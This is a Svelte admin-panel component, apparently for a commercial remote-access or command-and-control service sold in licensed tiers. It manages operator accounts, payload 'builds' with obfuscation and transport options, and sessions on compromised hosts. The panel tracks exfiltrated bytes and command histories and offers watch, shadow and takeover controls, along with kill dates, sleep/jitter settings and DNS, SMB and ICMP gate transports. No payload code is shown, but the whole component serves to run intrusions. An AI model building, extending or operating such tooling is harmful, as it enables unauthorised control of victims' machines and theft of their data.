        <code class="ak-reveal-key">{akNewKey.api_key}</code>
        <button class="tbtn tbtn-sm" on:click={() => { navigator.clipboard.writeText(akNewKey.api_key); actionMsg = 'Copied!' }}>COPY</button>
        <button class="tbtn tbtn-sm" on:click={() => akNewKey = null}>DISMISS</button>
      </div>
    </div>
    {/if}

    {#if apiKeysLoading}
      <div class="loading">Loading…</div>
    {:else if allApiKeys.length === 0}
      <p class="empty-msg">No API keys created yet</p>
    {:else}
      {#if apiKeysSelected.size > 0}
      <div class="bulk-bar">
        <span class="bulk-count">{apiKeysSelected.size} selected</span>
        <button class="tbtn tbtn-sm tbtn-warn" on:click={() => bulkApiKeysAction('revoke')} disabled={apiKeysBulkRunning}>REVOKE</button>
        <button class="tbtn tbtn-sm tbtn-danger" on:click={async () => { if(await askConfirm({ title: 'Delete API Keys', message: `Delete ${apiKeysSelected.size} key(s)?`, danger: true, confirmLabel: 'DELETE' })) bulkApiKeysAction('delete') }} disabled={apiKeysBulkRunning}>DELETE</button>
        <button class="tbtn tbtn-sm" on:click={() => apiKeysSelected = new Set()}>CLEAR</button>
      </div>
      {/if}
      <div class="table-scroll">
        <table class="log-table">
          <thead><tr>
            <th><input type="checkbox" on:change={(e) => { apiKeysSelected = e.target.checked ? new Set(allApiKeys.map(k=>k.id)) : new Set() }} checked={apiKeysSelected.size === allApiKeys.length && allApiKeys.length > 0} /></th>
            <th>PREFIX</th><th>NAME</th><th>USER</th><th>SCOPES</th>
            <th>LAST USED</th><th>CALLS</th><th>EXPIRES</th><th>STATUS</th><th></th>
          </tr></thead>
          <tbody>
            {#each allApiKeys as k}
              <tr class:row-revoked={k.revoked} class:row-selected={apiKeysSelected.has(k.id)}>
                <td><input type="checkbox" checked={apiKeysSelected.has(k.id)} on:change={(e) => { if(e.target.checked) apiKeysSelected.add(k.id); else apiKeysSelected.delete(k.id); apiKeysSelected = apiKeysSelected }} /></td>
                <td class="mono">{k.prefix}…</td>
                <td>{k.name}</td>
                <td>{k.username || k.user_id?.slice(0,8)}</td>
                <td>{(k.scopes || []).join(', ') || 'all'}</td>
                <td class:ak-stale={!k.revoked && (!k.last_used_at || Date.now()/1000 - k.last_used_at > 30*86400)}>{k.last_used_at ? new Date(k.last_used_at * 1000).toLocaleString() : '—'}</td>
                <td class="mono ak-calls">{k.use_count ?? 0}</td>
                <td>{k.expires_at ? new Date(k.expires_at * 1000).toLocaleDateString() : 'never'}</td>
                <td><span class="status-badge" class:suspended={k.revoked}>{k.revoked ? 'REVOKED' : 'ACTIVE'}</span></td>
                <td style="display:flex;gap:3px">
                  {#if !k.revoked}<button class="tbtn tbtn-sm tbtn-warn" on:click={() => revokeApiKey(k.id)}>REVOKE</button>{/if}
                  <button class="tbtn tbtn-sm tbtn-danger" on:click={() => deleteApiKey(k.id)}>DELETE</button>
                </td>
              </tr>
            {/each}
          </tbody>
        </table>
      </div>
    {/if}
  </div>
  {/if}

  {#if adminSection === 'backups'}
  <AdminBackups {CRON_PRESETS} {backupCreating} {backups} {backupsLoading} {createBackup} {createFullBackup} {deleteBackup} {downloadBackup} {fullBackupCreating} {loadBackupRemote} {loadBackupRetention} {loadBackupSchedule} {loadBackups} {loading} bind:remB2AppKey bind:remB2Bucket bind:remB2Endpoint bind:remB2KeyId bind:remPrefix bind:remS3AccessKey bind:remS3Bucket bind:remS3Prefix bind:remS3Region bind:remS3SecretKey bind:remSftpHost bind:remSftpPass bind:remSftpPath bind:remSftpPort bind:remSftpUser bind:remoteEnabled {remoteLoading} {remoteMsg} {remoteTestMsg} {remoteTesting} bind:remoteType {restoreBackup} bind:retKeepCount {retLoading} bind:retMaxAgeDays {retMsg} {retRunMsg} {retRunning} {runBackupRetention} {saveBackupRemote} {saveBackupRetention} {saveBackupSchedule} bind:schedCron bind:schedEnabled {schedLastRun} {schedLoading} {schedMsg} {schedNextRun} bind:schedType {testBackupRemote} {uploadBackup} {verifyBackup} {verifyResults}   />
  {/if}

  <!-- ═══════════════ USERS ═══════════════ -->
  {#if adminSection === 'users'}
  <AdminUsers bind:bulkExtendDays bind:bulkMsgText bind:bulkMsgType {bulkRunning} bind:bulkSelected bind:bulkTier bind:bulkUserAction {canAdmin} {copyKey} {creatableRoles} {createLicense} {createUser} {deleteUser} {detailUser} {error} {executeBulkUsers} {extend} bind:extendDays bind:extendUserId {filteredUsers} {fmtDate} {licCreating} bind:licDays bind:licDiscordId bind:licDiscordUsername {licGeneratedKey} bind:licSeats bind:licTemplate bind:licTier bind:licUsername {loading} bind:newDiscordId bind:newPassword bind:newRole bind:newUsername {openDetail} {revoke} {setRole} bind:tagFilter {toggleBulkAll} {toggleBulkUser} {userCreating} bind:userSearchQ {users}   />
  {/if}

  </div><!-- end admin-main -->

  <!-- User Detail Panel (always outside sections so it overlays) -->
  {#if detailUser}
    <div class="detail-overlay" on:click|self={closeDetail}>
    <div class="detail-panel">
      <div class="detail-header">
        <div class="detail-title-row">
          <h3 class="detail-title">{detailUser.username}</h3>
          <span class="detail-role" class:role-elevated={detailUser.role !== 'user'}>{detailUser.role}</span>
          <span class="detail-status" class:st-active={detailUser.status === 'active'} class:st-suspended={detailUser.status === 'suspended'} class:st-disabled={detailUser.status === 'disabled'} class:st-expired={detailUser.status === 'expired'}>{detailUser.status}</span>
          {#if detailUser.role !== 'owner' && (detailUser.role !== 'admin' || isOwner)}
            <button class="tbtn tbtn-impersonate" on:click={() => impersonateUser(detailUser.id, detailUser.username)}>LOGIN AS</button>
          {/if}
          {#if canSupport}<button class="tbtn tbtn-warn" on:click={() => revokeTokens(detailUser.id)}>REVOKE TOKENS</button>{/if}
          {#if canAdmin}<button class="tbtn tbtn-warn" on:click={() => forceUserPwChange(detailUser.id)}>FORCE PW CHANGE</button>{/if}
          {#if canAdmin}<button class="tbtn" on:click={() => exportUserData(detailUser.id, detailUser.username)}>EXPORT DATA</button>{/if}
          <button class="tbtn detail-close" on:click={closeDetail}>CLOSE</button>
        </div>
      </div>

      {#if detailLoading}
        <p class="empty-msg">Loading...</p>
      {:else}
        <!-- Account Info -->
        <div class="detail-section">
          <h4 class="ds-title">ACCOUNT</h4>
          <div class="info-grid">
            <div class="info-item"><span class="info-label">ID</span><span class="info-val mono">{detailUser.id}</span></div>
            <div class="info-item"><span class="info-label">DISCORD</span><span class="info-val">{detailUser.discord_id || '—'}</span></div>
            <div class="info-item"><span class="info-label">TELEGRAM</span><span class="info-val">{detailUser.telegram_chat_id || '—'}</span></div>
            <div class="info-item"><span class="info-label">CREATED</span><span class="info-val">{fmtDateFull(detailUser.created_at)}</span></div>
            <div class="info-item"><span class="info-label">LAST LOGIN</span><span class="info-val">{fmtDateFull(detailUser.last_login_at)}</span></div>
            <div class="info-item"><span class="info-label">LAST IP</span><span class="info-val mono">{detailUser.last_login_ip || '—'}</span></div>
            <div class="info-item"><span class="info-label">EXPIRES</span><span class="info-val">{detailUser.expires_at ? fmtDateFull(detailUser.expires_at) : 'Never'}</span></div>
            <div class="info-item"><span class="info-label">EXFIL TOTAL</span><span class="info-val">{fmtBytes(detailUser.exfil_total_bytes)}</span></div>
          </div>
          <div class="status-actions">
            <span class="info-label">SET STATUS</span>
            <button class="tbtn" class:tbtn-active={detailUser.status === 'active'} on:click={() => setStatus(detailUser.id, 'active')} disabled={statusChanging || !detailUser.license_active} title={!detailUser.license_active ? 'Requires a valid license' : ''}>active</button>
            <button class="tbtn tbtn-warn" class:tbtn-active={detailUser.status === 'suspended'} on:click={() => setStatus(detailUser.id, 'suspended')} disabled={statusChanging}>suspend</button>
            <button class="tbtn tbtn-danger" class:tbtn-active={detailUser.status === 'disabled'} on:click={() => setStatus(detailUser.id, 'disabled')} disabled={statusChanging}>disable</button>
            {#if statusChanging}<span class="status-saving">saving…</span>{/if}
            {#if statusMsg}<span class="status-result" class:status-err={statusMsg.startsWith('✗')}>{statusMsg}</span>{/if}
          </div>
        </div>

        <!-- Set Password -->
        {#if canAdmin}
        <div class="detail-section">
          <div class="ds-title-row">
            <h4 class="ds-title">SET PASSWORD</h4>
            <button class="tbtn tbtn-sm" on:click={() => {
              setPasswordExpanded = !setPasswordExpanded
              setPasswordValue = ''; setPasswordConfirm = ''
              setPasswordMsg = ''; setPasswordErr = ''
            }}>{setPasswordExpanded ? 'CANCEL' : 'SET'}</button>
          </div>
          {#if setPasswordExpanded}
            <div class="set-pw-form">
              <input type="password" bind:value={setPasswordValue} placeholder="New password"
                autocomplete="new-password" class="set-pw-input" />
              <input type="password" bind:value={setPasswordConfirm} placeholder="Confirm password"
                autocomplete="new-password" class="set-pw-input" />
              <button class="tbtn tbtn-warn" on:click={adminSetPassword}
                disabled={setPasswordLoading || !setPasswordValue || !setPasswordConfirm}>
                {setPasswordLoading ? 'Setting...' : 'CONFIRM SET PASSWORD'}
              </button>
              {#if setPasswordErr}<p class="set-pw-err">{setPasswordErr}</p>{/if}
            </div>
          {/if}
          {#if setPasswordMsg}<p class="set-pw-ok">{setPasswordMsg}</p>{/if}
        </div>
        {/if}

        <!-- 2FA / TOTP -->
        {#if canAdmin}
        <div class="detail-section">
          <div class="ds-row">
            <h4 class="ds-title">2FA / TOTP{twoFaLoading ? ' …' : ''}</h4>
            {#if twoFaStatus}
              {#if twoFaStatus.totp_enabled}
                <span class="tfa-chip tfa-ok">ENABLED</span>
              {:else if twoFaStatus.totp_pending}
                <span class="tfa-chip tfa-warn">PENDING SETUP</span>
              {:else}
                <span class="tfa-chip tfa-off">DISABLED</span>
              {/if}
              {#if twoFaStatus.require_totp}
                <span class="tfa-chip tfa-warn" title="User must enroll TOTP on next login">REQUIRED</span>
              {/if}
            {/if}
          </div>
          {#if twoFaStatus}
            <div class="tfa-info">
              {#if twoFaStatus.totp_enabled}
                <span class="tfa-detail">Backup codes remaining: {twoFaStatus.backup_codes_remaining}</span>
              {/if}
            </div>
            <div class="tfa-actions">
              {#if twoFaStatus.totp_enabled || twoFaStatus.totp_pending}
                <button class="tbtn tbtn-warn tbtn-sm" on:click={() => disableTotp(detailUser.id)}
                  disabled={twoFaLoading}>DISABLE TOTP</button>
              {/if}
              {#if !twoFaStatus.require_totp}
                <button class="tbtn tbtn-sm" on:click={() => setRequireTotp(detailUser.id, true)}
                  disabled={twoFaLoading}>FORCE REQUIRE</button>
              {:else}
                <button class="tbtn tbtn-sm" on:click={() => setRequireTotp(detailUser.id, false)}
                  disabled={twoFaLoading}>CLEAR REQUIRE</button>
              {/if}
            </div>
            {#if twoFaMsg}<p class="tfa-msg">{twoFaMsg}</p>{/if}
          {:else if !twoFaLoading}
            <p class="empty-msg">Could not load 2FA status</p>
          {/if}
        </div>
        {/if}

        {#if detailUser.groups?.length}
          <div class="detail-groups">
            {#each detailUser.groups as g}
              <span class="grp-badge">{g.name}</span>
            {/each}
          </div>
        {/if}

        <!-- User Tags -->
        <div class="detail-section">
          <h4 class="ds-title">TAGS <span class="ds-sub">(internal, never shown to user)</span></h4>
          <div class="tag-chips">
            {#each (detailUser.tags || []) as t}
              <span class="tag-chip">
                {t}
                {#if canSupport}
                  <button class="tag-rm" on:click={() => removeTag(detailUser.id, t)} title="Remove">×</button>
                {/if}
              </span>
            {/each}
            {#if !(detailUser.tags?.length)}
              <span class="empty-msg" style="margin:0">No tags</span>
            {/if}
          </div>
          {#if canSupport}
            <div class="tag-add-row">
              <input type="text" class="tag-add-input" bind:value={tagInput}
                placeholder="Add tag…" maxlength="64"
                on:keydown={e => e.key === 'Enter' && addTag(detailUser.id)} />
              <button class="tbtn tbtn-sm" on:click={() => addTag(detailUser.id)}
                disabled={tagAdding || !tagInput.trim()}>ADD</button>
            </div>
          {/if}
        </div>

        <!-- License Info -->
        {#if detailUser.license}
          <div class="detail-section">
            <h4 class="ds-title">LICENSE</h4>
            <div class="info-grid">
              <div class="info-item"><span class="info-label">TIER</span><span class="info-val tier-badge">{detailUser.license.tier}</span></div>
              {#if detailUser.license.template}
                <div class="info-item"><span class="info-label">TEMPLATE</span><span class="info-val">{detailUser.license.template.replace(/_/g, ' ')}</span></div>
              {/if}
              <div class="info-item"><span class="info-label">ORG</span><span class="info-val">{detailUser.license.org}</span></div>
              <div class="info-item"><span class="info-label">SEATS</span><span class="info-val">{detailUser.license.seats}</span></div>
              <div class="info-item"><span class="info-label">EXPIRES</span><span class="info-val">{fmtDate(detailUser.license.expires_at)}</span></div>
              <div class="info-item"><span class="info-label">STATUS</span><span class="info-val" class:active={detailUser.license_active} class:expired={!detailUser.license_active}>{detailUser.license_active ? 'ACTIVE' : 'EXPIRED'}</span></div>
            </div>
            <div class="tier-change-row">
              <span class="bulk-label">CHANGE:</span>
              <select bind:value={newTier}>
                <option value="">— keep tier —</option>
                <option value="basic">Basic</option>
                <option value="pro">Pro</option>
                <option value="elite">Elite</option>
              </select>
              <select bind:value={newTemplate}>
                <option value="">No template</option>
                <option value="windows_only">Windows Only</option>
                <option value="linux_only">Linux Only</option>
                <option value="android_only">Android Only</option>
                <option value="windows_linux">Win + Linux</option>
                <option value="windows_android">Win + Android</option>
                <option value="linux_android">Linux + Android</option>
                <option value="all_platforms">All Platforms</option>
              </select>
              <button class="tbtn tbtn-sm" on:click={changeTierTemplate} disabled={changingTier}>APPLY</button>
              {#if tierChangeMsg}<span class="perm-msg">{tierChangeMsg}</span>{/if}
            </div>
          </div>
        {:else if canSupport}
          <div class="detail-section">
            <h4 class="ds-title">LICENSE</h4>
            <p class="empty-msg" style="margin-bottom:0.75rem">No license assigned.</p>
            {#if !detailGrantExpanded}
              <button class="tbtn tbtn-sm" on:click={() => detailGrantExpanded = true}>GRANT LICENSE</button>
            {:else}
              <div class="grant-lic-form">
                <select bind:value={detailGrantTier}>
                  <option value="basic">Basic</option>
                  <option value="pro">Pro</option>
                  <option value="elite">Elite</option>
                </select>
                <input type="number" min="1" max="3650" bind:value={detailGrantDays} style="width:4.5rem" />
                <span class="info-label">days</span>
                <button class="tbtn tbtn-sm" on:click={grantLicenseForUser} disabled={detailGrantBusy}>
                  {detailGrantBusy ? 'Creating...' : 'CREATE & ACTIVATE'}
                </button>
                <button class="tbtn tbtn-sm" on:click={() => { detailGrantExpanded = false; detailGrantMsg = '' }}>CANCEL</button>
              </div>
              {#if detailGrantMsg}<span class="status-result" class:status-err={detailGrantMsg.startsWith('✗')}>{detailGrantMsg}</span>{/if}
            {/if}
          </div>
        {/if}

        <!-- Builds -->
        <div class="detail-section">
          <h4 class="ds-title">BUILDS ({detailUser.builds.length})</h4>
          {#if detailUser.builds.length === 0}
            <p class="empty-msg">No builds</p>
          {:else}
            <div class="mini-table-wrap">
              <table class="mini-table">
                <thead><tr><th>NAME</th><th>OS</th><th>TRANSPORT</th><th>ARCH</th><th>MODULES</th><th>CREATED</th></tr></thead>
                <tbody>
                  {#each detailUser.builds as b}
                    <tr>
                      <td>{b.name || '—'}</td>
                      <td>{b.target_os || '—'}</td>
                      <td>{b.transport || '—'}</td>
                      <td>{b.arch || '—'}</td>
                      <td class="mods-cell">{(b.modules || []).join(', ') || '—'}</td>
                      <td>{fmtDate(b.created_at)}</td>
                    </tr>
                  {/each}
                </tbody>
              </table>
            </div>
          {/if}
        </div>

        <!-- Sessions -->
        <div class="detail-section">
          <h4 class="ds-title">ACTIVE SESSIONS ({detailUser.sessions.length})</h4>
          {#if detailUser.sessions.length === 0}
            <p class="empty-msg">No active sessions</p>
          {:else}
            <div class="mini-table-wrap">
              <table class="mini-table">
                <thead><tr><th>HOSTNAME</th><th>ADDR</th><th>OS</th><th>VIA</th><th>EXFIL</th><th>LAST SEEN</th><th></th><th></th></tr></thead>
                <tbody>
                  {#each detailUser.sessions as s}
                    <tr class="clickable-row" class:row-active={cmdHistorySession === s.id}
                        on:click={() => loadCmdHistory(s.id)}>
                      <td>{s.hostname || '—'}</td>
                      <td class="mono">{s.addr}</td>
                      <td>{s.os}</td>
                      <td>{s.via}</td>
                      <td>{fmtBytes(s.exfil_bytes)}</td>
                      <td>{fmtDateFull(s.last_seen)}</td>
                      <td class="session-actions" on:click|stopPropagation>
                        <button class="tbtn tbtn-sm" on:click={() => startWatch(s.id, 'watch')}>WATCH</button>
                        <button class="tbtn tbtn-sm tbtn-warn" on:click={() => startWatch(s.id, 'shadow')}>SHADOW</button>
                        {#if canOperate}
                          {#if s.taken_over_by}
                            <button class="tbtn tbtn-sm" disabled={sessActionId === s.id}
                              on:click={() => doSessRelease(s.id)}>RELEASE</button>
                          {:else}
                            <button class="tbtn tbtn-sm tbtn-warn" disabled={sessActionId === s.id}
                              on:click={() => doSessTakeover(s.id)}>TAKEOVER</button>
                          {/if}
                          <button class="tbtn tbtn-sm" disabled={sessActionId === s.id}
                            on:click={() => { sessReassignId = sessReassignId === s.id ? null : s.id; reassignQuery=''; reassignTargetId='' }}>
                            REASSIGN
                          </button>
                        {/if}
                      </td>
                      <td class="cmd-toggle">{cmdHistorySession === s.id ? '▲' : '▼'}</td>
                    </tr>
                    {#if sessReassignId === s.id}
                      <tr class="sess-reassign-row">
                        <td colspan="8" on:click|stopPropagation>
                          <div class="sess-reassign-picker">
                            <span class="sess-reassign-label">REASSIGN TO</span>
                            <select class="filter-select" bind:value={reassignTargetId}>
                              <option value="">— select user —</option>
                              {#each users.filter(u => u.id !== detailUser.id) as u}
                                <option value={u.id}>{u.username}</option>
                              {/each}
                            </select>
                            <button class="tbtn tbtn-sm tbtn-warn" disabled={!reassignTargetId || sessActionId === s.id}
                              on:click={() => doSessReassign(s.id)}>
                              {sessActionId === s.id ? 'SENDING...' : 'CONFIRM'}
                            </button>
                            <button class="tbtn tbtn-sm" on:click={() => { sessReassignId = null; reassignTargetId = '' }}>CANCEL</button>
                          </div>
                        </td>
                      </tr>
                    {/if}
                    {#if cmdHistorySession === s.id}
                      <tr class="cmd-history-row">
                        <td colspan="8">
                          {#if cmdHistoryLoading}
                            <p class="empty-msg">Loading...</p>
                          {:else if cmdHistory.length === 0}
                            <p class="empty-msg">No commands recorded</p>
                          {:else}
                            <div class="cmd-history-list">
                              {#each cmdHistory as c}
                                <div class="cmd-entry">
                                  <span class="cmd-time">{fmtDateFull(c.created_at)}</span>
                                  <span class="cmd-user">{c.username || c.user_id?.substring(0,8) || '—'}</span>
                                  <span class="cmd-name">{c.command}</span>
                                  {#if c.args}<span class="cmd-args">{c.args.substring(0, 80)}</span>{/if}
                                  <span class="cmd-status" class:cmd-sent={c.status === 'sent'}
                                        class:cmd-ok={c.status === 'completed'}
                                        class:cmd-err={c.status === 'error'}>{c.status}</span>
                                </div>
                              {/each}
                            </div>
                          {/if}
                        </td>
                      </tr>
                    {/if}
                  {/each}
                </tbody>
              </table>
            </div>
          {/if}
        </div>

        <!-- Login History -->
        <div class="detail-section">
          <h4 class="ds-title">
            LOGIN HISTORY
            {#if loginHistoryLoading}<span class="ds-loading"> loading…</span>{/if}
          </h4>
          {#if true}
            {@const loginRows = loginHistoryFull.length ? loginHistoryFull : (detailUser.logins || [])}
            {@const commonIp = mostCommonIp(loginRows)}
            {#if loginRows.length === 0}
              <p class="empty-msg">{loginHistoryLoading ? 'Loading…' : 'No login records'}</p>
            {:else}
              <div class="mini-table-wrap">
                <table class="mini-table">
                  <thead><tr><th>TIMESTAMP</th><th>IP</th><th>LOCATION</th><th>DEVICE</th><th>STATUS</th></tr></thead>
                  <tbody>
                    {#each loginRows as l}
                      {@const suspicious = commonIp && l.ip && l.ip !== commonIp}
                      <tr class:lh-suspicious={suspicious} title={suspicious ? `Unusual IP (common: ${commonIp})` : ''}>
                        <td>{fmtDateFull(l.created_at)}</td>
                        <td class="mono">{l.ip || '—'}</td>
                        <td class="geo-cell">{l.city && l.country ? `${l.city}, ${l.country}` : l.country || '—'}</td>
                        <td class="lh-device">{parseDevice(l.user_agent)}</td>
                        <td><span class:active={l.success} class:expired={!l.success}>{l.success ? 'OK' : 'FAIL'}</span></td>
                      </tr>
                    {/each}
                  </tbody>
                </table>
              </div>
              <div class="lh-footer">
                {#if loginRows.length >= loginHistoryLimit}
                  <button class="tbtn tbtn-sm" on:click={() => loadLoginHistory(detailUser.id, loginHistoryLimit + 50)}
                    disabled={loginHistoryLoading}>LOAD MORE</button>
                {/if}
                <span class="lh-count">{loginRows.length} record{loginRows.length !== 1 ? 's' : ''}</span>
              </div>
            {/if}
          {/if}
        </div>

        <!-- Activity Timeline -->
        <div class="detail-section">
          <h4 class="ds-title">ACTIVITY</h4>
          {#if !detailUser.activity || detailUser.activity.length === 0}
            <p class="empty-msg">No activity</p>
          {:else}
            <div class="mini-table-wrap activity-list">
              {#each detailUser.activity.slice(0, activityLimit) as a}
                <div class="activity-row">
                  <span class="activity-time">{fmtDateFull(a.created_at)}</span>
                  <span class="activity-action">{a.action}</span>
                  {#if a.session_id}<span class="activity-meta">session: {a.session_id.substring(0,12)}…</span>{/if}
                </div>
              {/each}
            </div>
            {#if detailUser.activity.length > activityLimit}
              <button class="tbtn tbtn-sm activity-more" on:click={() => activityLimit += 20}>
                SHOW MORE ({detailUser.activity.length - activityLimit} remaining)
              </button>
            {/if}
          {/if}
        </div>

        <!-- Admin Notes -->
        <div class="detail-section">
          <h4 class="ds-title">NOTES ({detailUser.notes?.length || 0})</h4>
          {#each detailUser.notes || [] as n}
            <div class="note-card">
              <div class="note-meta">
                <span class="note-author">{n.author_username}</span>
                <span class="note-time">{fmtDateFull(n.created_at)}</span>
                <button class="tbtn tbtn-danger note-del" on:click={() => deleteNote(n.id)}>x</button>
              </div>
              <div class="note-text">{n.text}</div>
            </div>
          {/each}
          <div class="note-add">
            <input type="text" bind:value={noteText} placeholder="Add a note..." on:keydown={(e) => e.key === 'Enter' && addNote()} />
            <button class="tbtn" on:click={addNote} disabled={!noteText.trim()}>ADD</button>
          </div>
        </div>

        <!-- ═══ PERMISSION EDITOR ═══ -->
        {#if permEdit}
          <div class="detail-section perm-editor">
            <div class="perm-header">
              <h4 class="ds-title">PERMISSIONS</h4>
              {#if detailUser.has_custom_permissions}
                <span class="perm-badge-custom">CUSTOM</span>
              {:else}
                <span class="perm-badge-tier">TIER DEFAULT</span>
              {/if}
            </div>

            {#if permMsg}
              <div class="perm-msg" class:perm-msg-ok={permMsg === 'Saved' || permMsg.startsWith('Reset')}>{permMsg}</div>
            {/if}

            <!-- Template Selector -->
            <div class="perm-row">
              <span class="perm-label">APPLY TEMPLATE</span>
              <div class="perm-actions perm-tpl-row">
                <button class="tbtn" on:click={() => applyTemplate('windows_only')}>Win Only</button>
                <button class="tbtn" on:click={() => applyTemplate('linux_only')}>Linux Only</button>
                <button class="tbtn" on:click={() => applyTemplate('android_only')}>Android Only</button>
                <button class="tbtn" on:click={() => applyTemplate('windows_linux')}>Win + Linux</button>
                <button class="tbtn" on:click={() => applyTemplate('windows_android')}>Win + Android</button>
                <button class="tbtn" on:click={() => applyTemplate('linux_android')}>Linux + Android</button>
                <button class="tbtn" on:click={() => applyTemplate('all_platforms')}>All</button>
              </div>
            </div>

            <!-- Modules -->
            <div class="perm-group">
              <h5 class="pg-title">MODULES</h5>
              <p class="pg-hint">Click to cycle: allowed → blocked → forced → allowed</p>
              <div class="mod-grid">
                {#each ALL_MODULES as m (m + permVer)}
                  {@const st = modState(m)}
                  <button class="mod-chip" class:mc-allowed={st === 'allowed'} class:mc-blocked={st === 'blocked'} class:mc-forced={st === 'forced'}
                          on:click={() => cycleModState(m)}>
                    <span class="mc-icon">{st === 'blocked' ? '✕' : st === 'forced' ? '◆' : '✓'}</span>
                    {m}
                  </button>
                {/each}
              </div>
            </div>

            <!-- Obfuscation -->
            <div class="perm-group">
              <h5 class="pg-title">OBFUSCATION</h5>
              <p class="pg-hint">Click to cycle: default → forced on → forced off → default</p>
              <div class="mod-grid">
                {#each OBFUSC_KEYS as o (o.key + permVer)}
                  {@const st = obfState(o.key)}
                  <button class="mod-chip" class:mc-sub={o.parent !== null} class:mc-allowed={st === 'default'} class:mc-forced={st === 'forced'} class:mc-blocked={st === 'blocked'}
                          on:click={() => cycleObf(o.key)}>
                    <span class="mc-icon">{st === 'forced' ? '◆' : st === 'blocked' ? '✕' : '—'}</span>
                    {o.label}
                  </button>
                {/each}
              </div>
            </div>

            <!-- Limits -->
            <div class="perm-group">
              <h5 class="pg-title">LIMITS</h5>
              <p class="pg-hint">0 = unlimited</p>
              <div class="limit-grid">
                {#each [
                  ['max_builds', 'Max Builds'],
                  ['max_sessions', 'Max Sessions'],
                  ['max_exfil_size_mb', 'Max Exfil (MB)'],
                  ['max_api_calls_per_day', 'API Calls / Day'],
                ] as [key, label]}
                  <div class="limit-row">
                    <label>{label}</label>
                    <input type="number" min="0" value={permEdit[key] || 0}
                           on:input={(e) => setPermVal(key, parseInt(e.target.value) || 0)} />
                  </div>
                {/each}
              </div>
            </div>

            <!-- Target OS -->
            <div class="perm-group">
              <h5 class="pg-title">ALLOWED TARGETS — OS</h5>
              <p class="pg-hint">Empty = all allowed</p>
              <div class="chip-row">
                {#each ALL_OS as os (os + permVer)}
                  {@const sel = (permEdit.allowed_targets?.os || []).includes(os)}
                  <button class="mod-chip" class:mc-allowed={sel} class:mc-off={!sel}
                          on:click={() => { permEdit.allowed_targets = permEdit.allowed_targets || {os:[], arch:[]}; toggleList(permEdit.allowed_targets.os, os) }}>
                    {os}
                  </button>
                {/each}
              </div>
            </div>

            <!-- Target Arch -->
            <div class="perm-group">
              <h5 class="pg-title">ALLOWED TARGETS — ARCH</h5>
              <div class="chip-row">
                {#each ALL_ARCH as a (a + permVer)}
                  {@const sel = (permEdit.allowed_targets?.arch || []).includes(a)}
                  <button class="mod-chip" class:mc-allowed={sel} class:mc-off={!sel}
                          on:click={() => { permEdit.allowed_targets = permEdit.allowed_targets || {os:[], arch:[]}; toggleList(permEdit.allowed_targets.arch, a) }}>
                    {a}
                  </button>
                {/each}
              </div>
            </div>

            <!-- Transports -->
            <div class="perm-group">
              <h5 class="pg-title">ALLOWED TRANSPORTS</h5>
              <p class="pg-hint">Empty = all allowed</p>
              <div class="chip-row">
                {#each ALL_TRANSPORTS as t (t + permVer)}
                  {@const sel = (permEdit.allowed_transports || []).includes(t)}
                  <button class="mod-chip" class:mc-allowed={sel} class:mc-off={!sel}
                          on:click={() => { permEdit.allowed_transports = permEdit.allowed_transports || []; toggleList(permEdit.allowed_transports, t) }}>
                    {t}
                  </button>
                {/each}
              </div>
            </div>

            <!-- Formats -->
            <div class="perm-group">
              <h5 class="pg-title">ALLOWED FORMATS</h5>
              <p class="pg-hint">Empty = all allowed</p>
              <div class="chip-row">
                {#each ALL_FORMATS as f (f + permVer)}
                  {@const sel = (permEdit.allowed_formats || []).includes(f)}
                  <button class="mod-chip" class:mc-allowed={sel} class:mc-off={!sel}
                          on:click={() => { permEdit.allowed_formats = permEdit.allowed_formats || []; toggleList(permEdit.allowed_formats, f) }}>
                    {f}
                  </button>
                {/each}
              </div>
            </div>

            <!-- Gate Transports -->
            <div class="perm-group">
              <h5 class="pg-title">ALLOWED GATE TRANSPORTS</h5>
              <p class="pg-hint">Empty = all allowed</p>
              <div class="chip-row">
                {#each ['tcp', 'http', 'ws', 'dns', 'smb', 'icmp'] as t (t + permVer)}
                  {@const sel = (permEdit.allowed_gate_transports || []).includes(t)}
                  <button class="mod-chip" class:mc-allowed={sel} class:mc-off={!sel}
                          on:click={() => { permEdit.allowed_gate_transports = permEdit.allowed_gate_transports || []; toggleList(permEdit.allowed_gate_transports, t) }}>
                    {t}
                  </button>
                {/each}
              </div>
            </div>

            <!-- Allowed Listener Ports -->
            <div class="perm-group">
              <h5 class="pg-title">ALLOWED LISTENER PORTS</h5>
              <p class="pg-hint">Empty = all ports allowed. Applies to builds and gates.</p>
              <div class="ports-editor">
                <div class="chip-row">
                  {#each (permEdit.allowed_listener_ports || []) as port}
                    <span class="port-chip">
                      {port}
                      <button class="port-remove" on:click={() => {
                        permEdit.allowed_listener_ports = (permEdit.allowed_listener_ports || []).filter(p => p !== port)
                        permDirty = true; permVer++
                      }}>&times;</button>
                    </span>
                  {/each}
                </div>
                <form class="port-add-row" on:submit|preventDefault={() => {
                  const v = parseInt(portInput)
                  if (v > 0 && v <= 65535 && !(permEdit.allowed_listener_ports || []).includes(v)) {
                    permEdit.allowed_listener_ports = [...(permEdit.allowed_listener_ports || []), v]
                    permDirty = true; permVer++
                  }
                  portInput = ''
                }}>
                  <input type="number" class="port-input" bind:value={portInput} min="1" max="65535" placeholder="Add port..." />
                  <button type="submit" class="tbtn tbtn-sm">ADD</button>
                </form>
              </div>
            </div>

            <!-- Feature Flags -->
            <div class="perm-group">
              <h5 class="pg-title">FEATURES</h5>
              <div class="flag-grid">
                {#each FEATURE_FLAGS as ff (ff.key + permVer)}
                  <label class="flag-toggle">
                    <input type="checkbox" checked={permEdit[ff.key] ?? (ff.default ?? true)}
                           on:change={(e) => setPermVal(ff.key, e.target.checked)} />
                    <span>{ff.label}</span>
                  </label>
                {/each}
              </div>
            </div>

            <!-- Forced Settings -->
            <div class="perm-group">
              <h5 class="pg-title">FORCED SETTINGS</h5>
              <div class="limit-grid">
                <div class="limit-row">
                  <label>Forced Kill Date</label>
                  <input type="datetime-local" value={permEdit.forced_kill_date ? new Date(permEdit.forced_kill_date * 1000).toISOString().slice(0,16) : ''}
                         on:input={(e) => setPermVal('forced_kill_date', e.target.value ? Math.floor(new Date(e.target.value).getTime()/1000) : null)} />
                </div>
                <div class="limit-row">
                  <label>Min Sleep (sec)</label>
                  <input type="number" min="0" value={permEdit.forced_sleep_min || 0}
                         on:input={(e) => setPermVal('forced_sleep_min', parseInt(e.target.value) || 0)} />
                </div>
                <div class="limit-row">
                  <label>Min Jitter (%)</label>
                  <input type="number" min="0" max="100" value={permEdit.forced_jitter_min || 0}
                         on:input={(e) => setPermVal('forced_jitter_min', parseInt(e.target.value) || 0)} />
                </div>
              </div>
            </div>
